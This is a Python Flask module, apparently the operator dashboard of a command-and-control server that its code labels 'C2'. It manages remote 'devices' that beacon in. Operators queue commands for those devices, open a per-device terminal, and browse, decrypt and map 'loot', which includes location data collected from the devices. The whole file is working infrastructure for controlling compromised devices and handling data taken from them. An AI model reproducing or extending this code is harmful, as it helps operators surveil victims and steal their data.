"""
Dashboard blueprint. Mounts at /ui in the main Flask app.
"""

import time
import uuid
import logging
from datetime import datetime, timedelta
from functools import wraps

from flask import (
    Blueprint, render_template, request, jsonify, g, redirect, url_for,
    session,
)
from sqlalchemy import func, or_, and_, desc

from config import Config
from extensions import db
from models import (
    Device, CommandQueue, Loot, ChunkSession, Operator, AuditLog,
    AuditAnchor, DeadmanState, DecryptJob,
)
from models_ratchet import DeviceRatchetState, AttestationRecord
from auth import ROLE_RANK
from crypto_layer import issue_operator_session, verify_operator_session
from validation import valid_device_id, valid_uuid4, as_int, as_str

logger = logging.getLogger("C2-Dashboard")

dashboard_bp = Blueprint(
    "dashboard", __name__,
    url_prefix="/ui",
    template_folder="templates",
    static_folder="static",
    static_url_path="/static",
)

SESSION_COOKIE = "c2_op_session"


def current_operator():
    tok = request.cookies.get(SESSION_COOKIE, "")
    if not tok:
        return None
    data = verify_operator_session(Config.MASTER_KEY, tok, int(time.time()))
    if data is None:
        return None
    return Operator.query.filter_by(username=data["sub"],
                                    active=True).first()


def require_role(role: str):
    def deco(fn):
        @wraps(fn)
        def wrapper(*a, **kw):
            op = current_operator()
            if op is None:
                if request.headers.get("HX-Request"):
                    return "", 401, {"HX-Redirect": url_for("dashboard.login")}
                return redirect(url_for("dashboard.login"))
            if ROLE_RANK.get(op.role, 0) < ROLE_RANK.get(role, 0):
                return jsonify({"err": "forbidden"}), 403
            g.operator = op
            return fn(*a, **kw)
        return wrapper
    return deco


def _set_session_cookie(resp, token: str, ttl: int):
    resp.set_cookie(
        SESSION_COOKIE, token,
        max_age=ttl, httponly=True,
        secure=Config.REQUIRE_TLS,
        samesite="Lax", path="/",
    )
    return resp


# ─────────────────────────────────────────────────────────────────────
# Login / logout
# ─────────────────────────────────────────────────────────────────────
@dashboard_bp.route("/login", methods=["GET"])
def login():
    return render_template("login.html", origin=Config.WEBAUTHN_ORIGIN)


@dashboard_bp.route("/login/key", methods=["POST"])
def login_with_key():
    data = request.get_json(silent=True) or {}
    username = as_str(data.get("username"), 64)
    raw_key = as_str(data.get("key"), 256)
    if not username or not raw_key:
        return jsonify({"err": "invalid_credentials"}), 400
    op = Operator.query.filter_by(username=username, active=True).first()
    if op is None or not op.verify_key(raw_key):
        return jsonify({"err": "unauthorized"}), 401
    if op.key_expires_at and op.key_expires_at < datetime.utcnow():
        return jsonify({"err": "key_expired"}), 401
    now = int(time.time())
    token = issue_operator_session(
        Config.MASTER_KEY, op.username, op.role,
        Config.OPERATOR_SESSION_TTL, now)
    op.last_used_at = datetime.utcnow()
    db.session.commit()
    resp = jsonify({"ok": True, "role": op.role})
    return _set_session_cookie(resp, token, Config.OPERATOR_SESSION_TTL)


@dashboard_bp.route("/login/webauthn/challenge", methods=["POST"])
def webauthn_challenge():
    from operator_webauthn import generate_challenge
    data = request.get_json(silent=True) or {}
    username = as_str(data.get("username"), 64)
    if not username:
        return jsonify({"err": "missing_username"}), 400
    challenge = generate_challenge()
    session["webauthn_challenge"] = challenge
    session["webauthn_user"] = username
    return jsonify({"challenge": challenge, "rpId": Config.WEBAUTHN_RP_ID})


@dashboard_bp.route("/login/webauthn/verify", methods=["POST"])
def webauthn_verify():
    from operator_webauthn import verify_assertion
    data = request.get_json(silent=True) or {}
    username = session.get("webauthn_user") or ""
    challenge = session.get("webauthn_challenge") or ""
    if not username or not challenge:
        return jsonify({"err": "no_challenge"}), 400
    ok, reason = verify_assertion(username, data, challenge)
    if not ok:
        return jsonify({"err": reason}), 401
    op = Operator.query.filter_by(username=username, active=True).first()
    if op is None:
        return jsonify({"err": "unauthorized"}), 401
    now = int(time.time())
    token = issue_operator_session(
        Config.MASTER_KEY, op.username, op.role,
        Config.OPERATOR_SESSION_TTL, now)
    op.last_used_at = datetime.utcnow()
    db.session.commit()
    session.pop("webauthn_challenge", None)
    session.pop("webauthn_user", None)
    resp = jsonify({"ok": True, "role": op.role})
    return _set_session_cookie(resp, token, Config.OPERATOR_SESSION_TTL)


@dashboard_bp.route("/logout", methods=["POST", "GET"])
def logout():
    resp = redirect(url_for("dashboard.login"))
    resp.delete_cookie(SESSION_COOKIE, path="/")
    return resp


# ─────────────────────────────────────────────────────────────────────
# Pages
# ─────────────────────────────────────────────────────────────────────
@dashboard_bp.route("/", methods=["GET"])
@require_role("viewer")
def dashboard():
    now = datetime.utcnow()
    online_cutoff = now - timedelta(
        seconds=Config.DELIVERY_TIMEOUT_SECONDS * 2)
    stats = {
        "devices_total": Device.query.count(),
        "devices_active": Device.query.filter_by(status="active").count(),
        "devices_online": Device.query.filter(
            Device.last_seen >= online_cutoff).count(),
        "loot_total": Loot.query.count(),
        "loot_bytes": int(db.session.query(
            func.coalesce(func.sum(Loot.size_bytes), 0)).scalar() or 0),
        "commands_queued": CommandQueue.query.filter_by(
            status="queued").count(),
        "commands_inflight": CommandQueue.query.filter_by(
            status="delivered").count(),
        "chunks_open": ChunkSession.query.filter_by(status="open").count(),
        "decrypts_pending": DecryptJob.query.filter_by(
            status="pending").count(),
        "region": Config.REGION,
    }
    recent_loot = Loot.query.order_by(desc(Loot.timestamp)).limit(10).all()
    recent_cmds = CommandQueue.query.order_by(
        desc(CommandQueue.created_at)).limit(10).all()
    return render_template("dashboard.html",
                           stats=stats, recent_loot=recent_loot,
                           recent_cmds=recent_cmds)


@dashboard_bp.route("/devices", methods=["GET"])
@require_role("viewer")
def devices():
    q = Device.query
    status = request.args.get("status")
    if status and status in ("active", "offline", "disabled", "revoked"):
        q = q.filter_by(status=status)
    search = request.args.get("q", "").strip()
    if search:
        like = f"%{search}%"
        q = q.filter(or_(Device.id.ilike(like)))
    devices_list = q.order_by(desc(Device.last_seen)).limit(500).all()
    return render_template("devices.html", devices=devices_list,
                           status=status, search=search)


@dashboard_bp.route("/devices/<device_id>", methods=["GET"])
@require_role("viewer")
def device_detail(device_id: str):
    if not valid_device_id(device_id):
        return "invalid device id", 400
    dev = db.session.get(Device, device_id)
    if dev is None:
        return "not found", 404
    cmds = CommandQueue.query.filter_by(device_id=device_id) \
        .order_by(desc(CommandQueue.created_at)).limit(50).all()
    loot = Loot.query.filter_by(device_id=device_id) \
        .order_by(desc(Loot.timestamp)).limit(20).all()
    ratchet = db.session.get(DeviceRatchetState, device_id)
    attest = AttestationRecord.query.filter_by(device_id=device_id) \
        .order_by(desc(AttestationRecord.verified_at)).limit(5).all()
    return render_template("device_detail.html",
                           device=dev, commands=cmds, loot=loot,
                           ratchet=ratchet, attestations=attest)


@dashboard_bp.route("/devices/<device_id>/terminal", methods=["GET"])
@require_role("operator")
def terminal(device_id: str):
    if not valid_device_id(device_id):
        return "invalid device id", 400
    dev = db.session.get(Device, device_id)
    if dev is None:
        return "not found", 404
    return render_template("terminal.html", device=dev)


@dashboard_bp.route("/commands", methods=["GET"])
@require_role("viewer")
def commands():
    q = CommandQueue.query
    status = request.args.get("status")
    if status and status in ("queued", "delivered", "acked"):
        q = q.filter_by(status=status)
    device_id = request.args.get("device_id")
    if device_id and valid_device_id(device_id):
        q = q.filter_by(device_id=device_id)
    rows = q.order_by(desc(CommandQueue.created_at)).limit(500).all()
    return render_template("commands.html", commands=rows,
                           status=status, device_id=device_id)


@dashboard_bp.route("/loot", methods=["GET"])
@require_role("viewer")
def loot():
    device_id = request.args.get("device_id", "")
    limit = as_int(request.args.get("limit", 50), 1,
                   Config.MAX_PAGE_SIZE) or 50
    cursor_ts = request.args.get("cursor_ts", "")
    cursor_id = as_int(request.args.get("cursor_id", 0), 0,
                       2**63 - 1) or 0

    q = Loot.query
    if device_id and valid_device_id(device_id):
        q = q.filter_by(device_id=device_id)
    if cursor_ts and cursor_id:
        try:
            ts_dt = datetime.fromisoformat(cursor_ts)
            q = q.filter(or_(
                Loot.timestamp < ts_dt,
                and_(Loot.timestamp == ts_dt, Loot.id < cursor_id)))
        except ValueError:
            pass
    rows = q.order_by(desc(Loot.timestamp),
                      desc(Loot.id)).limit(limit + 1).all()
    has_more = len(rows) > limit
    rows = rows[:limit]
    next_cursor = None
    if has_more and rows:
        last = rows[-1]
        next_cursor = {
            "ts": last.timestamp.isoformat() if last.timestamp else "",
            "id": last.id,
        }
    return render_template("loot.html", loot=rows, device_id=device_id,
                           next_cursor=next_cursor, limit=limit)


@dashboard_bp.route("/loot/<int:loot_id>", methods=["GET"])
@require_role("viewer")
def loot_detail(loot_id: int):
    row = db.session.get(Loot, loot_id)
    if row is None:
        return "not found", 404
    return render_template("loot_detail.html", loot=row)


@dashboard_bp.route("/map", methods=["GET"])
@require_role("viewer")
def map_view():
    return render_template("map.html")


@dashboard_bp.route("/audit", methods=["GET"])
@require_role("admin")
def audit():
    q = AuditLog.query
    action = request.args.get("action")
    if action:
        q = q.filter_by(action=action)
    actor = request.args.get("actor")
    if actor:
        q = q.filter_by(actor=actor)
    rows = q.order_by(desc(AuditLog.timestamp)).limit(500).all()
    anchors = AuditAnchor.query.order_by(
        desc(AuditAnchor.created_at)).limit(20).all()
    return render_template("audit.html", rows=rows, anchors=anchors,
                           action=action, actor=actor)


@dashboard_bp.route("/operators", methods=["GET"])
@require_role("admin")
def operators():
    from models import WebAuthnCredential
    ops = Operator.query.order_by(Operator.username).all()
    creds = WebAuthnCredential.query.all()
    return render_template("operators.html", operators=ops, credentials=creds)


@dashboard_bp.route("/deadman", methods=["GET"])
@require_role("admin")
def deadman():
    state = DeadmanState.query.first()
    return render_template("deadman.html", state=state,
                           threshold=Config.DEADMAN_THRESHOLD,
                           total=Config.DEADMAN_TOTAL_SHARES)


# ─────────────────────────────────────────────────────────────────────
# HTMX partials
# ─────────────────────────────────────────────────────────────────────
@dashboard_bp.route("/_/devices", methods=["GET"])
@require_role("viewer")
def hx_devices():
    q = Device.query
    status = request.args.get("status")
    if status and status in ("active", "offline", "disabled", "revoked"):
        q = q.filter_by(status=status)
    rows = q.order_by(desc(Device.last_seen)).limit(500).all()
    return render_template("partials/device_row.html", devices=rows)


@dashboard_bp.route("/_/commands", methods=["GET"])
@require_role("viewer")
def hx_commands():
    device_id = request.args.get("device_id", "")
    q = CommandQueue.query
    if device_id and valid_device_id(device_id):
        q = q.filter_by(device_id=device_id)
    rows = q.order_by(desc(CommandQueue.created_at)).limit(200).all()
    return render_template("partials/command_row.html", commands=rows)


# ─────────────────────────────────────────────────────────────────────
# JSON API
# ─────────────────────────────────────────────────────────────────────
@dashboard_bp.route("/api/stats", methods=["GET"])
@require_role("viewer")
def api_stats():
    now = datetime.utcnow()
    online_cutoff = now - timedelta(
        seconds=Config.DELIVERY_TIMEOUT_SECONDS * 2)
    return jsonify({
        "devices_total": Device.query.count(),
        "devices_online": Device.query.filter(
            Device.last_seen >= online_cutoff).count(),
        "loot_total": Loot.query.count(),
        "commands_queued": CommandQueue.query.filter_by(
            status="queued").count(),
        "commands_inflight": CommandQueue.query.filter_by(
            status="delivered").count(),
        "server_time": now.isoformat(),
    })


@dashboard_bp.route("/api/devices", methods=["GET"])
@require_role("viewer")
def api_devices():
    rows = Device.query.order_by(desc(Device.last_seen)).limit(500).all()
    return jsonify([{
        "id": d.id, "status": d.status,
        "last_seen": d.last_seen.isoformat() if d.last_seen else None,
        "protocol": d.protocol_version,
        "beacon": d.beacon_interval,
        "ratchet_srv2dev": d.ratchet_srv2dev,
        "ratchet_dev2srv": d.ratchet_dev2srv,
    } for d in rows])


@dashboard_bp.route("/api/devices/<device_id>/commands", methods=["POST"])
@require_role("operator")
def api_send_command(device_id: str):
    if not valid_device_id(device_id):
        return jsonify({"err": "invalid_device_id"}), 400
    data = request.get_json(silent=True) or {}
    command = as_str(data.get("command"), Config.MAX_COMMAND_LEN)
    if not command:
        return jsonify({"err": "invalid_command"}), 400
    dev = db.session.get(Device, device_id)
    if dev is None:
        return jsonify({"err": "not_found"}), 404
    depth = CommandQueue.query.filter_by(
        device_id=device_id, status="queued").count()
    if depth >= Config.MAX_QUEUE_DEPTH:
        return jsonify({"err": "queue_full"}), 429
    entry = CommandQueue(
        device_id=device_id,
        command_id=str(uuid.uuid4()),
        command=command,
        status="queued",
    )
    db.session.add(entry)
    db.session.commit()
    g.operator.last_used_at = datetime.utcnow()
    db.session.commit()
    return jsonify({
        "ok": True,
        "command_id": entry.command_id,
        "queued_at": entry.created_at.isoformat(),
    })


@dashboard_bp.route("/api/devices/<device_id>/commands", methods=["GET"])
@require_role("viewer")
def api_device_commands(device_id: str):
    if not valid_device_id(device_id):
        return jsonify({"err": "invalid_device_id"}), 400
    rows = CommandQueue.query.filter_by(device_id=device_id) \
        .order_by(desc(CommandQueue.created_at)).limit(100).all()
    return jsonify([{
        "id": c.id, "command_id": c.command_id,
        "delivery_id": c.delivery_id,
        "status": c.status,
        "command": c.command[:200],
        "result_status": c.result_status,
        "result": (c.result_blob or "")[:2000],
        "created_at": c.created_at.isoformat() if c.created_at else None,
        "acked_at": c.acked_at.isoformat() if c.acked_at else None,
    } for c in rows])


@dashboard_bp.route("/api/loot/<int:loot_id>/decrypt", methods=["POST"])
@require_role("operator")
def api_decrypt_loot(loot_id: int):
    row = db.session.get(Loot, loot_id)
    if row is None:
        return jsonify({"err": "not_found"}), 404
    job_id = str(uuid.uuid4())
    job = DecryptJob(id=job_id, operator=g.operator.username,
                     loot_id=loot_id, status="pending")
    db.session.add(job)
    db.session.commit()
    try:
        from celery_app import decrypt_loot_task
        decrypt_loot_task.apply_async(args=[loot_id], task_id=job_id)
    except Exception as e:
        logger.warning("celery enqueue failed: %s", e)
        from celery_app import decrypt_loot_task
        result = decrypt_loot_task(loot_id)
        job.status = "complete" if result.get("integrity_ok") else "failed"
        job.completed_at = datetime.utcnow()
        db.session.commit()
        return jsonify({"job_id": job_id, "status": job.status,
                        "content": result.get("content"),
                        "integrity_ok": result.get("integrity_ok", False)})
    return jsonify({"job_id": job_id, "status": "pending"}), 202


@dashboard_bp.route("/api/decrypt/<job_id>", methods=["GET"])
@require_role("operator")
def api_decrypt_status(job_id: str):
    if not valid_uuid4(job_id):
        return jsonify({"err": "invalid_job_id"}), 400
    job = db.session.get(DecryptJob, job_id)
    if job is None or job.operator != g.operator.username:
        return jsonify({"err": "not_found"}), 404
    try:
        from celery.result import AsyncResult
        res = AsyncResult(job_id)
        if res.ready():
            result = res.result or {}
            if job.status == "pending":
                job.status = "complete" if result.get("integrity_ok") \
                    else "failed"
                job.completed_at = datetime.utcnow()
                if "err" in result:
                    job.error = result["err"][:255]
                db.session.commit()
            return jsonify({
                "job_id": job_id, "status": job.status,
                "content": result.get("content"),
                "integrity_ok": result.get("integrity_ok", False),
            })
    except Exception:
        pass
    return jsonify({"job_id": job_id, "status": job.status}), 200


@dashboard_bp.route("/api/deadman/heartbeat", methods=["POST"])
@require_role("admin")
def api_deadman_heartbeat():
    from routing import deadman_heartbeat
    data = request.get_json(silent=True) or {}
    raw = data.get("shares", [])
    if not isinstance(raw, list):
        return jsonify({"err": "invalid_shares"}), 400
    ok, reason = deadman_heartbeat(raw)
    return jsonify({"ok": ok, "reason": reason})


@dashboard_bp.route("/api/deadman/disarm", methods=["POST"])
@require_role("admin")
def api_deadman_disarm():
    st = DeadmanState.query.first()
    if st:
        st.armed = False
        db.session.commit()
    return jsonify({"ok": True})


@dashboard_bp.route("/api/audit/anchor", methods=["POST"])
@require_role("admin")
def api_audit_anchor():
    from merkle_audit import anchor_root
    result = anchor_root()
    try:
        from transparency_log import publish_anchor
        if result.get("status") == "anchored":
            publish_anchor(result)
    except Exception:
        pass
    return jsonify(result)


@dashboard_bp.route("/api/map/points", methods=["GET"])
@require_role("viewer")
def api_map_points():
    rows = db.session.query(Loot).filter(
        Loot.data_type == "location"
    ).order_by(desc(Loot.timestamp)).limit(500).all()
    return jsonify([{
        "device_id": r.device_id,
        "loot_id": r.id,
        "time": r.timestamp.isoformat() if r.timestamp else None,
    } for r in rows])
